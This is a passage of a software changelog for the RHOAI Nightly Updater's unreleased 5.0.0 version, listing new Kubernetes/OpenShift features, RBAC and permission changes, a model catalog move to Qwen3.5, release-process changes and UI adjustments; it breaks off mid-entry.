# Changelog

All notable changes to the RHOAI Nightly Updater. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and versions follow
`vMAJOR.MINOR.PATCH`:

- **MAJOR**: the deploy contract changed (`TEMPLATE_REVISION` in
  `deploy/template.yaml`, RBAC, anything that needs the template re-applied).
  Upgrading needs a full redeploy: the release's `install.sh`, or
  `git checkout vX.Y.Z && make upgrade`.
- **MINOR**: features, same template.
- **PATCH**: fixes.

A section reads `- unreleased` until the release commit replaces it with the
release date (`YYYY-MM-DD`); the release guard (`scripts/release.sh check`)
only accepts a tag whose version is the top dated section. Pre-releases of a
version (`vX.Y.Z-alpha.N`, `-beta.N`, `-rc.N`, from 4.1.0 on) are tagged
while its section still reads `- unreleased`, and get no section of their
own. See [CONTRIBUTING.md](CONTRIBUTING.md#releases).

## [5.0.0] - unreleased

Template revision 10: a full redeploy ([UPGRADING.md](docs/UPGRADING.md#upgrade-to-v500)). Revision 10
(from 9, which 5.0.0-alpha.4 has; 8 up to alpha.3) adds the new chat models'
names to the ServiceAccount's HTTPRoute and MaaSModelRef rules; a pre-release
install shows "deployment is out of date" until it is redeployed.

### Added

- **Dashboard Dev Deploy and Revert on RHOAI 3.7.** RHOAI 3.7 deploys the
  dashboard module's operator through PlatformModule `dashboard` instead of
  the Platform. Deploy now opts the operator out, asks the PlatformModule to
  reconcile once (annotation `rhoai-nightly-updater/reconcile-requested`,
  removed again once it has let go of the operator) and then sets the build.
  Revert to default removes the opt-out and, unless the PlatformModule has
  already taken the operator back by itself, asks it to reconcile once the
  same way, waits for the release and removes the annotation. When the tool
  cannot set the annotation, Revert names the `oc annotate
  platformmodules.config.opendatahub.io` commands to run. Update, Install a
  different build, Re-deploy and the hard reset end a 3.7 session through the
  same Revert. New requests with the signed-in user's token: get and patch
  `config.opendatahub.io/platformmodules` (SECURITY.md, Dashboard Dev); the
  ServiceAccount gains nothing. The Dashboard Dev page, the session warnings
  and the Update, Install a different build and Re-deploy dialogs say this.
  Seen live on RHOAI 3.7.0-ea.1 (2026-12-15): Deploy of the latest main build
  (13 of 13 containers) and Revert back to the release, each request removed.

- **Diagnostics: webhooks whose Service is gone.** A new check, Webhook Services,
  lists every validating and mutating admission webhook outside RHOAI (and
  RHOAI's own while an RHOAI install is in progress) whose Service does not
  exist (seen during the RHCL 1.5 upgrade, where such webhooks rejected API
  calls), with the commands to inspect it and, for an OLM operator, whether
  the CSV named in olm.owner is present, terminating or absent. A webhook
  with failurePolicy Ignore is listed as info. It only reads, with
  permissions the app already has, and deletes nothing.
- **Diagnostics: aggregated APIs that are down.** A new check, Aggregated
  APIs, lists every APIService served by a Service that the API server
  reports unavailable (its `Available` condition is `False`): in plain words
  keyed to the reason (the Service no longer exists, has no ready endpoints,
  or cannot be reached; an unrecognised reason gets a generic text, and the
  raw reason and message are never shown), since when, and who made it (the
  CSV named in olm.owner and whether it is present, being deleted or gone;
  otherwise its labels, Helm release or owner references), with
  `oc get apiservice <name> -o yaml` and the commands for its Service, pods
  and CSVs. A down aggregated API breaks API discovery and keeps namespaces
  from finishing deletion. It suggests deleting an APIService only when its
  Service is still gone when read again, its CSV is absent and no owner
  reference names another owner, never for one OpenShift manages. Only
  valid Kubernetes names go into its commands (the API server checks an
  APIService's Service reference for presence only).
  `Available` `Unknown` or not set is listed as info. It deletes nothing. New
  ServiceAccount rule (owner-approved 2026-11-30): `list` on
  `apiregistration.k8s.io` `apiservices`, in `deploy/template.yaml` and the
  gitops profile's RBAC; an install still on an older template gets "Cannot
  evaluate" and is told to redeploy from the current template
  ([SECURITY.md](SECURITY.md#reading-apiservices-500)).
- **ModelExpressServers hold kserve like models do.** The Kserve module
  waits for every ModelExpressServer that carries its auth-delegator
  finalizer (set only on servers with `spec.security.mode: enforce`), one
  being deleted included, so the hard reset, setting kserve to Removed, the
  repair and Clean up now count those as they count LLMInferenceServices: the plan blocks, the change checks again right
  before its write or delete, and one stuck terminating is called so. No
  ModelExpressServer API means none; any other failed read blocks. They
  are listed with the signed-in cluster-admin's own token (the plan,
  Diagnostics and every change carry it; without it the check blocks), and
  only their metadata and `spec.security.mode` are decoded; a running
  server in enforce mode counts before its finalizer appears. The
  ServiceAccount gets no permission for them, as a server's
  spec can hold a Redis URL with credentials (owner decision 2026-11-30;
  [SECURITY.md](SECURITY.md#reading-modelexpressservers-500)).
- **MaaS test sign-in (Keycloak).** On the MaaS tab, for cluster-admins
  once MaaS's tenant is Ready: a Red Hat build of Keycloak with three test
  users (`rnu-kc:org-admin`, `rnu-kc:org-member`, `rnu-kc:no-org`) connected
  to the tenant's external OIDC sign-in (`AITenant.spec.oidc`, a MaaS Tech
  Preview), labelled "Test identity provider, not a supported production
  setup". **Check** shows a test user's token claims next to MaaS's
  requirements and calls `/maas-api/v1/models` with it; **Show password**
  reads a password on request. Set up needs a model published through MaaS first (maas-controller
  writes `spec.oidc` into its gateway only when it reconciles an access
  policy), refuses a `spec.oidc` someone else
  set, and points MaaS only at a host whose Route the default router
  admitted for it (the host is predictable). Clean up revokes the test
  users' API keys with their own tokens first (never the admin's OpenShift
  token), removes the realm from the tenant, and waits until the gateway's
  AuthPolicy no longer names it and Kuadrant reports it enforced (or, without
  that status, the gateway refuses a test user's token twice in a row), with
  no test-user token still accepted. A key made between the revocation and
  that moment cannot be ruled out. So Clean up then ends with the test users
  unverified, and only then gives the commands that list and revoke their
  keys without crossing the MaaS gateway. The admin's confirmation counts
  only after a Clean up verified the drop. The test users are named
  `rnu-kc:<kind>`: MaaS owns keys by user name alone, and the OpenShift OAuth
  server allows no User name with ":" (unless it starts with `b64:`). On a
  cluster that signs users in through external OIDC instead of the OAuth
  server, that guarantee does not hold. A realm an earlier build imported
  (users `rnu-kc-<kind>`) gets its keys listed, not revoked. Set up refuses to
  go on with such a realm. it removes `spec.oidc` only while it
  is this tool's, and keeps the namespace and the operator. Every
  read and change uses the admin's own token; no ServiceAccount permission
  and no template change. New user-token requests (owner sign-off at golden
  review): creates and deletes in `rhoai-nightly-updater-keycloak`, the
  tenant Secret's delete, the `aitenants` patch and the Routes `list` there
  ([SECURITY.md](SECURITY.md#maas-test-sign-in-keycloak-500)).

- **Project recipes for users who are not cluster-admins.** On the
  Environment page, "Run a recipe in this project" runs the parts a user
  chooses in one of their own data science projects (project S3 storage, its
  pipeline server, the workbench, a catalog model inside the cluster, the
  playground, the MLflow samples), one after the other, each with the
  project action the page already offers. A part their role does not allow
  is shown disabled with the reason, and a run that includes one is refused
  before it starts; cluster steps (install, the DataScienceCluster, project
  creation, Kueue, MaaS, shared S3, MLflow setup, the model registry, the
  inference gateway) are refused on the server. The run holds the project's
  lock, checks the user's permissions again before each part (a role taken
  away mid-run stops it before the next part), and is recorded under
  `recipeRun.p.<namespace UID>` in the operation ConfigMap (at most 8 KiB
  each, 32 kept, pruned after 7 days or once the project is gone). Stop,
  Cancel, Resume and Clean up (only what the run created, matched by UID;
  storage volumes kept) are for whoever started it and for cluster-admins;
  a cluster-admin's Resume runs with their own token and the starter stays
  the owner. Every step writes only in the project, a cluster-admin's too.
  Other members see the steps' states only, and a new run does not replace
  another member's unfinished one. Run and Clean up ask for confirmation
  first; Clean up says up front which parts it leaves unchanged and asks to
  take the dashboard connection off workbenches that use it. The playground
  step needs a chat model the playground can use. Run records keep no API
  server text. No new ServiceAccount or user-token
  permission (golden counts only).

- **Dashboard Dev runs a dev dashboard-operator.** An "Operator build" choice
  next to the dashboard build: keep the installed operator (default), or run
  `quay.io/opendatahub/odh-dashboard-operator` of the same PR or main build,
  each tag resolved to its own digest. It runs with the installed release's
  CRDs and RBAC, which the tool never changes. New user-token request:
  `patch` on the recorded `platforms.config.opendatahub.io` (Revert's
  reconcile request; owner sign-off at golden review).

- **Models for users who are not cluster-admins.** In one of their own
  data science projects, a project's admins and editors can deploy and
  delete the models of the tool's catalog on the Environment page
  (`POST /api/resources/models/project/stream`, a project action), reached
  only inside the cluster with token authentication off. This is narrower
  than the non-admin design: a model through the inference gateway, or
  with token authentication, stays a cluster-admin's (the Models tab,
  unchanged), because through a gateway the route exists before anything
  can confirm that the gateway checks its callers, and inside the cluster
  token authentication protects nothing. Asking for either is refused.
  Nothing outside the project changes. The cluster facts the setup needs
  are read by the ServiceAccount with rules it already has and reduced to
  the project (whether the model fits: fits or may not fit). A deploy can
  be cancelled before the model is created and at each check of its ready
  wait. A delete is refused while any MaaSModelRef in the project targets
  the model (a check before the delete). `GET /api/resources/models/exposures`
  answers a user for one of their projects. Users' model records count in
  the records caps (a ceiling of 400 model entries of at most 1 KiB);
  every user's entry together stays within one budget of 500 KiB. Snapshot
  record writes are conditional on what they read (the first one
  create-only) and retried after another updater pod's write.
- **Project S3 storage.** A project's admins can set up, repair and
  delete S3 storage in their own project (SeaweedFS `nightly-s3`, with
  its volume, key Secret and NetworkPolicy; no Route), with their own
  token, from the user Environment view; its admins and editors then set
  up and delete a pipeline server on it, with the dashboard connection
  `nightly-s3-connection` ("Project S3 storage (RHOAI Nightly
  Updater)"). Only the S3 API (8333) and the S3 gateway's gRPC (18333,
  which refuses callers from outside the pod) are on the pod network
  (master, volume and filer listen on 127.0.0.1 in the pod), and a
  NetworkPolicy,
  written and read back before the pod starts, lets in only that port from
  the project and RHOAI's applications namespace; IAM writes stay off; the
  updater sends no request to it. No Secret that holds the project's key has a name the
  ServiceAccount may read. A pipeline server stays on the storage it was
  set up on; cluster-admins keep using the shared storage, and can repair
  and delete a project's. Delete keeps the volume unless its name is
  typed, and is refused while a pipeline server uses the storage. Clean
  up everything offers each recorded project storage, its volume unticked.
  No template change ([SECURITY.md](SECURITY.md#project-s3-storage-500)).
- **Project actions for users who are not cluster-admins.** In one of
  their own data science projects, a project's admins and editors can set
  up, start, stop and delete the workbench, set up and delete the
  playground, and add and remove the MLflow sample data on the Environment
  page. Each action runs with their own token after an access review with
  that token allows every request it can make (the requests are derived
  from the code by the RBAC scan, plus the dashboard's gen-ai API's and
  MLflow's at pinned sources); otherwise it is refused before anything is
  written, naming what is missing and who can grant it. A button the user
  may not use says why (`GET /api/resources/projects/capabilities`).
  Cluster-admins are unchanged, except that the workbench and playground
  actions hold the project's lock instead of the cluster's (an admin's MLflow
  samples action keeps the cluster lock: it may restart the shared MLflow). The activity log shows a user
  their own entries; users' records are capped (100 projects, 10 per user;
  cluster-admins' records are outside the caps). `DEV_ROLE=user` tries the
  non-admin path in local development. No template change
  ([SECURITY.md](SECURITY.md#project-actions-for-non-admins-500)).
- **Project actions: banners, Cancel and their own activity bucket.** A
  running project action shows a banner: to a cluster-admin with who
  started it, to its starter as "Your action (<label>) in project <P> is
  running", and to the other users of that project without a name;
  projects a user cannot see (also one deleted and made again under its
  name) show nothing. A workbench setup, a playground setup and a user's
  MLflow sample changes can be cancelled by whoever started them or a
  cluster-admin (`POST /api/operation/cancel`), after a confirmation that
  says what the action leaves; a cluster-admin's own MLflow sample changes
  hold the cluster lock (they may restart the shared MLflow) and cannot be
  cancelled. A cancel is a request: the action stops at
  its next safe point and keeps what it made as its own failure there
  would; a request in flight always finishes, and an action that finishes
  first is recorded as done. Activity entries now store their scope
  (cluster or project) and the actor's role; users' entries are kept
  apart (40, 5 per user, trimmed first) so they never evict
  cluster-admins' history. A user's cluster-operation banner reads "A
  cluster operation is running since HH:MM. Project actions can start
  when it ends." No template change.
- **Set up again on a model's card.** The Models tab's model card menu has
  **Set up again** next to Delete model: the model's own setup, in place
  (the same model, project and way it is reached), which applies this
  tool's current spec, such as `--enable-force-include-usage`, and publishes
  a model reached through MaaS again when its publication is missing. Its
  confirmation says that KServe restarts the model when its spec changes,
  and which vLLM options change. The messages that said to set a model up
  again on the Models tab had no such action for an existing model. The
  card's **vLLM options** now shows the options the model runs with (they
  were the catalog's), with the catalog's when they differ.
- **Observability: MaaS usage logs and dashboards on the Environment page.**
  A new **Observability** tab (and Overview row) sets up RHOAI's monitoring
  as its docs do (odh-observability `docs/usage-logs.md`,
  `docs/observability-modes.md`): the Cluster Observability Operator, the
  Red Hat build of OpenTelemetry and the Loki Operator (after cert-manager,
  default channels, as odh-gitops installs them), a bucket with a key of
  its own on the tool's S3 storage and the documented Secret, and
  `spec.monitoring.metrics.storage` and `spec.monitoring.usageLogs` (test
  size `1x.demo`, the default StorageClass) in the DSCInitialization, then
  waits for the stack. The cost (about 51Gi of disks) is shown first. It
  flags the collector's missing certificates (a product bug, with the manual
  fix labelled as not in RHOAI's docs) and dashboards Perses has not taken
  yet. Clean up puts back only the recorded fields, then deletes the
  recorded disks and certificates, the Secret, the SeaweedFS user and the
  bucket; the operators stay. The ServiceAccount gains `list` on LokiStacks
  and PersesDashboards, not PersesDatasources ([SECURITY.md](SECURITY.md#observability-usage-logs-and-dashboards)).
  The S3 storage cannot be deleted while usage logs use it.
- **Distributed workloads (Kueue) on the Environment page.** A new
  **Distributed workloads** tab (and Overview row) sets Kueue up exactly as
  the RHOAI docs do with self-managed queues: its prerequisites install the
  cert-manager Operator and the Red Hat build of Kueue from OperatorHub
  (default channel, all namespaces), then set the DataScienceCluster's
  `kueue` to `Unmanaged` and wait for RHOAI's Kueue CR `cluster`. Set up
  creates ResourceFlavor `nightly-kueue-cpu`, a non-preemptive ClusterQueue
  `nightly-kueue` (6 CPUs, 20 GiB) for the chosen project only, LocalQueue
  `nightly-kueue` (never `default`) and the project label
  `kueue.openshift.io/managed=true`, plus optional RayCluster and RayJob
  samples (image editable, default `quay.io/modh/ray:2.47.1-py311-cu121`;
  sized as the CodeFlare SDK's defaults: head 1 CPU / 5 GiB requested, up to
  2 CPUs / 8 GiB, one worker 1 CPU / 3 GiB, up to 6 GiB) for the dashboard's
  Workload metrics and Infrastructure pages (Observe & monitor). An
  opt-in, with its own confirmation, sets the dashboard's `disableKueue` to
  false and adds a Queue hardware profile. Refused when Kueue does not
  serve `v1beta2`, runs outside OLM, or has `labelPolicy: None`. Clean up
  deletes only what the tool recorded and restores what nobody changed;
  the operators stay. The Models tab's hardware profile follows the
  dashboard's Kueue rule in Kueue projects. New user-token rights only; no
  ServiceAccount change.
- **Workbench on the Environment page.** A new **Workbench** tab (and
  Overview row) sets up a Jupyter workbench `nightly-workbench` in a data
  science project exactly as the dashboard's Create workbench does: the
  image RHOAI marks as its default workbench image, the dashboard's default
  hardware profile (with its Kueue rule), its storage size and class, the
  pipeline server's S3 connection by annotation, and nothing the workbench
  controllers add themselves. It shows the dashboard's state (Starting,
  Running, Stopping, Stopped, Failed) with **Open**, **Start**, **Stop**
  (the dashboard's own patches) and **Delete**, which keeps the storage
  `nightly-workbench-storage` unless you tick it; kept storage shows on the
  tab and in Clean up, where it can be deleted on its own. Refused on RHOAI 2.x and
  when no hardware profile fits. Clean up offers the workbenches, storage
  unticked. All reads and writes use your own token (new user-token
  rights only; no ServiceAccount change).
- **Environment recipes (backend, first version).** A recipe
  (`rhoai-nightly-updater/v1alpha1`, YAML or JSON, no secrets) describes a
  dev cluster: an RHOAI build (latest, a nightly line or an image; kept or
  updated when one is installed), the release's default
  DataScienceCluster, a project (created by the recipe or an existing
  one), Pipelines and MLflow. `POST /api/recipes/plan` says what a run
  would do and why it would refuse (one-time setup missing, Argo CD
  managing the operator, a build that does not resolve, a project that is
  not the recipe's, a half installed operator, a part this version does
  not run yet), each refusal with a fix code and the page that fixes it,
  and each step with its typical and longest duration.
  `POST /api/recipes/run` runs it on the server as one operation that holds the cluster lock until its last step, each step
  with its own 15-minute budget and the sign-in checked again before it;
  closing the browser does not stop it, Stop after this step
  (`POST /api/recipes/stop`) does. `POST /api/recipes/resume` continues a
  failed, stopped or interrupted run, skipping what is set up and keeping
  the pinned build and what earlier attempts set up. `GET /api/recipes/run`
  has the run record and, once it ended, its Clean up request as the
  cluster shows it: only what is the run's alone, the project a recipe
  created (its pipeline server goes with it) and the DataScienceCluster
  components the run turned on that are still Managed. The S3 storage,
  MLflow and a pipeline server in an existing project are never in it:
  Clean up everything on the Environment page removes them. All are admin-only and refused in the gitops profile. A project the recipe
  created is removed by Clean up (`recipeProject`) only with its label,
  its recorded UID and every leftover confirmed. No new ServiceAccount
  permission ([SECURITY.md](SECURITY.md#environment-recipes-500),
  [CLUSTER_CHANGES §8](docs/CLUSTER_CHANGES.md#environment-recipes-the-recipe-project-500),
  [RUNBOOK §5.1](RUNBOOK.md#51-environment-recipe-runs-resume-interrupted-sign-in-again)).

- **Recipes page (cluster-admins).** Build a recipe in a form, review what
  the run would do (each step with how long it usually takes and at most,
  each problem with a link to the page that fixes it), then follow the run
  step by step, stop it after a step, resume it, and clean up what is only
  its own: the project the recipe created (with everything in it,
  including its pipeline server, once what it holds is confirmed) and the
  DataScienceCluster components it turned on. The Clean up dialog lists
  what it leaves in place (the S3 storage, MLflow, a pipeline server in an
  existing project) and links to the Environment page.

- **Recipes: every Environment feature, and Dashboard Dev.** A recipe now
  also runs the MLflow samples, Models as a Service (development or
  CloudNativePG database), the Models prerequisites and a catalog model
  in the project (reached the recommended way, through the default
  gateway, through MaaS or only inside the cluster), publishing it
  through MaaS, the playground, the model registry (with its sample
  model), a workbench (with the tool's S3 Connection when the project has
  the pipeline server), distributed workloads (Kueue, as the Distributed
  workloads tab sets them up, with its samples and, off by default, the
  dashboard's cluster-wide Kueue setting) and a Dashboard Dev main or pull
  request build, deployed last. Each step calls what the Environment or Dashboard Dev
  page's own button calls, and checks the cluster first, so a resume
  skips what is set up; how the model is reached is resolved once and
  kept for a resume. New optional recipe fields: `features.modelRegistry`
  (`enabled`, `sample`), `features.workbench` (`enabled`) and
  `features.kueue` (`enabled`, `rayCluster`, `rayJob`, `rayImage`,
  `dashboardOptIn`); recipes without them read as before. Clean up also
  offers, unticked, the MaaS platform, the model registry and the
  distributed workloads setup, but only those the run created: each
  carries the run's annotation from its creation, and is removed only
  while it still has it, the recorded UID and is this tool's. The form has a switch and the
  few options of each feature. A Dashboard Dev pull request whose images
  are not published blocks the plan, and a step counts as done only once
  what it set up works (the model serves, MaaS accepts it, the dashboard
  rolls out). No new permission
  ([RUNBOOK §5.1](RUNBOOK.md#51-environment-recipe-runs-resume-interrupted-sign-in-again)).

- **Pre-releases.** A version can now be tried out before it is released:
  `make release VERSION=v5.0.0-rc.1` tags a pre-release (`-alpha.N`,
  `-beta.N` or `-rc.N`, numbered from 1), on `main` or on an `integ/*`
  branch; the release itself is still tagged on `main` only. A template
  change still needs a new MAJOR version, but it is now checked against the
  last release only: the pre-releases of one version may change the template
  among themselves, so a new major is iterated with pre-releases and
  released once, instead of a new major for every iteration (1.0.0 on
  2026-10-06 to 4.0.0 on 2026-11-20). The release guard wants the
  version's CHANGELOG section still `- unreleased`, the version above the
  last release, and
  `deploy/chart/Chart.yaml` naming the pre-release itself
  (`version: 5.0.0-rc.1`, `appVersion: "v5.0.0-rc.1"`). A pre-release
  publishes its own image tag (`:v5.0.0-rc.1`, written once), `install.sh`
  and release notes that start by saying it is not for general use; it
  never moves `:v5` or `:latest`, and `promote-latest` refuses it. On
  GitHub it is marked as a pre-release and never "Latest", so
  `releases/latest` (the README's install command) stays on the last
  release; GitLab Releases have no such flag, so it is named
  "v5.0.0-rc.1 (pre-release)". The app's update check never offers a
  pre-release; an updater that runs one is offered its release (or a later
  one) once it is out. `install.sh`, `make deploy`/`upgrade` on a
  pre-release checkout, and `make rollback TAG=v5.0.0-rc.1` take
  pre-release versions. The Helm chart's tag check reads pre-release tags
  too: a chart refuses an `IMAGE` tagged with another pre-release or with
  its release (`:v5.0.0-rc.1@sha256:...` in a 5.0.0 chart, and the other
  way round), since their templates may differ; before, a tag with a suffix
  passed the check. How to: [CONTRIBUTING.md](CONTRIBUTING.md#pre-releases).
- **Model registry on the Environment page.** A Model registry tab (and an
  Overview row) sets up one registry, `nightly-registry`, as the
  dashboard's Create model registry dialog does with the default database,
  so it shows in the dashboard; it first turns on the DataScienceCluster
  component that runs registries (`aiHub` on RHOAI 3.6, `modelregistry`
  before) when needed. Set up can register a sample model (the Models
  tab's model) as the dashboard's Register model form does. Delete and
  Clean up remove only the registry this tool created, with its database
  and registered models. Clean up can also turn the component back off
  (it says that `aiHub` also removes the Model Catalog), only when this
  tool turned it on and no registry is left. New user-token requests only
  (create, get, delete and, for that check, list ModelRegistries; get the
  registry's Service); the ServiceAccount's RBAC is unchanged.

- **Dismiss this hard reset.** The Components page's card of a stopped
  hard reset has a second action that forgets the recorded hard reset
  (`POST /api/components/dsc/hard-reset/dismiss`, cluster-admins, under
  the operation lock): it clears only the record in ConfigMap
  `rhoai-nightly-updater-operation` (key `dscHardReset`), and nothing on
  the cluster changes. Its confirmation says what that gives up: the tool
  stops putting back the marks the reset had not put back yet, so those
  fields count as set by someone else; marks already back stay and still
  apply. Its review token covers the record exactly as stored and is its
  own (a token reviewed for Finish never dismisses, and the other way
  round), and the clear is a JSON Patch that tests that stored value, so a
  record edited or replaced since the review is kept. The page offers it
  only when the server would allow it: not while an earlier create of the
  reset may still be stored, nor while an operation runs. A record Finish
  cannot act on (a DataScienceCluster that is not the reset's, or one being
  deleted) and one of a reset stopped before its delete are now shown with
  only this action. No new permission: the record write is the existing
  `patch` on that ConfigMap.

### Changed

- **The CPU model catalog moves to Qwen3.5 and Granite Embedding R2.** New:
  `qwen35-0-8b` (Qwen3.5 0.8B, the new default chat model; it can call
  tools, but not reliably), `qwen35-2b` (Qwen3.5 2B, the model for tool
  calling and MCP, thinking off by default), `qwen35-4b` (Qwen3.5 4B, more
  reliable tool calling for larger workers) and
  `granite-embedding-english-r2` (768 dimensions, texts up to 8192 tokens).
  Retired: `qwen25-05b-instruct`, `qwen3-1-7b` and
  `granite-embedding-125m-english` are no longer offered on the Models tab,
  in new recipe runs or for a project's models (a new run naming one is
  refused, never switched to another model), but models of them this tool
  set up stay manageable: listed with a "retired from the catalog" note,
  checked, published, unpublished, deleted, cleaned up, and set up again in
  place exactly as their entry says (which gives a model set up by 4.0.1 or
  earlier `--enable-force-include-usage` and its token, so it can be
  published), keeping what others set on the model (a node selector,
  tolerations, volumes) as a normal setup does. A project's admin or
  editor does the same on their own
  Environment view for a model of their project this tool set up there
  (inside the cluster, token authentication off), with their own
  permissions; any other retired model there is a cluster-admin's to set
  up again. A recorded recipe run that sets one up resumes only where
  this tool already has it in the project, checked before any step. A
  recipe with no model now sets up Qwen3.5 0.8B; runs and MaaS records
  written by 5.0.0-alpha.4 or earlier that name no model keep meaning
  Qwen2.5. API requests that delete, unpublish or check a model must name
  it. To use Granite R2 for data embedded with Granite 125M, embed it again
  (the same 768 dimensions, other vectors); the dashboard playground's own
  built-in embedding model does not change, and R2's 8192 tokens take the
  playground's 800-token chunks, which 125M's 512 refused. The new models
  need a vLLM CPU image of Red Hat AI Inference 3.5.0 or later (RHOAI 3.6
  GA and 3.7 presets); their memory sizes are provisional until measured
  again. The Kueue setup's quota grows with the largest model to 14 CPUs,
  60Gi and 27Gi of ephemeral storage; a ClusterQueue or hardware profile an
  earlier version made reads outdated only when it is too small for a model
  offered, naming them. A registry with the sample of before 5.0.0
  (Qwen2.5) shows it as the sample; a new registry's sample is Qwen3.5
  0.8B.

- **User Environment: the project recipe card is easier to use.** It sits at
  the top of the project, right under the project picker, and has two
  zones: the current or last run (its steps as a progress stepper, steps
  that never ran read "Not run", a cancelled run reads Cancelled, the
  outcome as an inline alert, and the run's own Stop and Cancel or Resume and
  Clean up) and the new run (each part with what it sets up, how long it
  usually takes, the part it needs first, and "Already set up" for a part
  the project has; the model choice under the Model part). Run recipe is the
  card's one primary button and says what is missing when clicked, instead
  of a grey button with a tooltip; the choices clear once a run starts; the
  confirmation names what each part makes and how long the run takes.
  While a recipe runs, the part it sets up shows "Being set up by the
  recipe" and the parts after it "Waiting for the recipe"; a cancel shows
  Cancelling at once. The Clean up dialog says exactly what stays (the
  workbench's storage, the S3 data volume) and what goes with a part (the
  pipeline server's run history). The card's run and step labels use the app's
  run vocabulary (the Recipes page's: Cancelled is grey with a ban icon, and
  Cancelling and Will not run join it). The parts' removals use the secondary danger style, a part's
  permission refusals are said under its buttons with a lock, model
  addresses are copyable, the S3 storage card's long text and the sample
  pipeline how-to fold away, the cluster-admin note is an expandable alert
  under the project picker, and the banners say "has been running since".
- **Admin pages follow PatternFly more closely.** The MaaS tab's test sign-in
  leads with what needs the admin, is an empty state with one action when not
  set up, and a summary (issuer, client, namespace) once connected, its parts
  behind a toggle; Check results and passwords open in the test user's own
  table row (passing claims collapsed, results read Meets, Missing or Doesn't
  match), and the organization caveat links the runbook. The test sign-in
  section follows MaaS's own Clean up, and each "What ... creates" toggle
  names its feature. Confirmations that list their changes show them right
  after the summary, before the data-loss alert; Keycloak's Clean up moves
  what stays into a collapsed section. Environment tabs that do not fit go
  into a "More" menu that names the selected tab. Distributed workloads
  without a chosen project shows an empty state that says to choose one, and
  Turn back (the Kueue component) is a link that says what it restores.
  Recipes: a run that ended shows its outcome, Resume and Clean up above the
  steps, collapses the steps done before a failure, and each failed step says
  why; run labels use one vocabulary (Running, Done, Failed, Stopped...) with
  an icon each; and why Review and run, Stop, Resume, Clean up or Delete are
  off shows under them, not only on hover. Dashboard Dev: one choice of what
  to deploy (a pull request or the latest main build) and one Deploy button
  that checks the PR number when clicked; a newer build of the running PR or
  main is an alert in the session card with "Deploy PR #N again", which deploys
  the session's PR, flavor and operator build (Cancel leaves the form as it
  was); the Deploy
  card's label reads "Deployed: PR #N" in blue, not as a warning; and why
  Deploy or Revert is off shows under the buttons.

- **Dashboard Dev no longer pauses the dashboard operator.** Deploy opts
  `dashboard-operator` out of Platform management (`opendatahub.io/managed:
  "false"`), waits for the Platform to drop its owner, sets only the existing
  `RELATED_IMAGE_*` values and waits until the operator has rolled the
  dashboard out and it is Ready. Revert removes the opt-out, asks the recorded
  Platform to reconcile once (`rhoai-nightly-updater/reconcile-requested`)
  and waits until the release is back; a session left by the pause of
  earlier versions (up to 5.0.0-alpha.3) is scaled back up first. The MaaS portal and
  observability keep reconciling during a session. Removed: the scale-to-0
  path, the replica bookkeeping, the stale-runlevel and deletion-deadlock
  warnings and the MaaS portal's pause note. A removed dashboard reads as no
  session. Diagnostics no longer flags the tool's own opt-out during a live
  session, and flags a dashboard operator Dashboard Dev left detached.
  Every Revert, a migration from the pause included, reports success only
  once the release is observed; the pause's session stays on the operator
  until then, so a Revert repeated after a failed check, or after the
  updater restarted between the scale-up and the check, checks again. A redeploy within a session reads the
  release from the DataScienceCluster and refuses when it cannot. The
  DataScienceCluster hard reset ends a Dashboard Dev session first.

- **Fewer docs screenshots, kept current at release.** The docs keep 15
  light-only page-level images (from 87 files: light and dark pairs, GIFs,
  banners, dialogs and Diagnostics states) and describe the rest in text
  that quotes the UI. Branches no longer regenerate images: the release
  pass does (`make docs-screenshots`, byte-stable when the UI did not
  change, and failing on any `/api` read the docs mock does not answer).
  `make docs-stale` lists images whose sources changed since their capture
  (a warning in CI), and the release guard stops a final release while one
  is stale. README images are plain Markdown, which GitLab shows.

- **Diagnostics: the JobSet Operator's commands install cert-manager
  first.** The OpenShift documentation installs the cert-manager Operator
  for Red Hat OpenShift before the JobSet Operator (and odh-gitops installs
  them together), but the JobSet bundle declares no OLM dependency, so the
  printed commands left it out. When cert-manager is not installed they now
  install it first (from the cluster's catalog, as its own problem does),
  in a block of its own that must succeed before the JobSet block runs
  (each a subshell with `set -e`, so a failed step neither starts JobSet
  nor closes the shell), and each instruction names its operator;
  while its install runs they wait for it; when it is installed the
  evidence says so. `JobSetOperator/cluster` is still created from the
  CSV's example when it is missing.
- **Components: Create says what a missing prerequisite operator does.**
  The Create DataScienceCluster preview says that a component reporting a
  prerequisite operator as not installed stays not ready until an
  administrator installs it, and where the page and Diagnostics show it.
  The create's result now stays on the page once the DataScienceCluster
  exists (it disappeared with the empty state), above the live rows, with
  the same pointer. Create itself does not wait: the rows show each
  component as RHOAI reports it.
- **The recipe's DataScienceCluster step lists the components that are not
  ready.** After it creates the release's default DataScienceCluster, the
  step also waits, within the same 5 minutes as for the DataScienceCluster's
  conditions (never for Ready), until every component CR in
  `components.platform.opendatahub.io` has reported its own conditions for
  its current generation (proven by the status or by its `Ready` or
  `ProvisioningSucceeded` condition). Its result then lists each component
  whose own `ProvisioningSucceeded` or `Ready` is not True, with that condition's
  reason and message as RHOAI wrote them (provisioning failures first, such
  as trainer's "dependency not met: JobSet Operator is not installed" on a
  cluster without JobSet: RHOAI's default turns trainer on, and RHOAI does
  not install JobSet), names those that have not reported yet, and still
  succeeds. No component is named in the code.
- **Setups refuse when the DataScienceCluster cannot be read.** Setting up a
  pipeline server or MLflow used to go ahead when the DataScienceCluster
  could not be read; it now stops before any change with
  `prerequisites_unknown` ("Blocked: prerequisites could not be checked").
  A served version whose objects the conversion webhook cannot convert (a
  500, or a 429 from the watch cache, naming the webhook) is still skipped
  for the next one; any other error (a plain 500, 403, a network error)
  blocks, as does a conversion failure at every version. Cluster facts a change needs
  (RHOAI's namespaces, component states, the control plane, the dashboard's
  and MLflow's addresses) are read with the ServiceAccount's read-only
  facts client; the ServiceAccount gains no permission.
- **Operation locks prepared for project actions (no visible change).** The
  cluster lock is one entry of a lock table now: project locks (by namespace
  UID) are entries of the same operation ConfigMap, a cluster operation and a
  project action refuse each other, one project action runs per user and at
  most 20 at once (no route takes a project lock yet). Each updater pod writes
  the operation and activity ConfigMaps through one writer, so it never
  conflicts with itself; one heartbeat renews all of a pod's locks in one
  tested JSON patch, and losing one stops only its operation. `GET
  /api/operation` adds `operations`, the list of running and interrupted
  operations; the earlier fields are unchanged. No new permission.

- **No "..." after button labels and progress text.** Buttons and menu
  items that open a dialog read as their action (**Clean up everything**,
  **Turn back**, **Install**, **Delete workbench**), progress and loading
  text is a plain phrase beside its spinner ("Loading builds"), and a
  reason shown among sentences is one ("Checking your permissions."), as
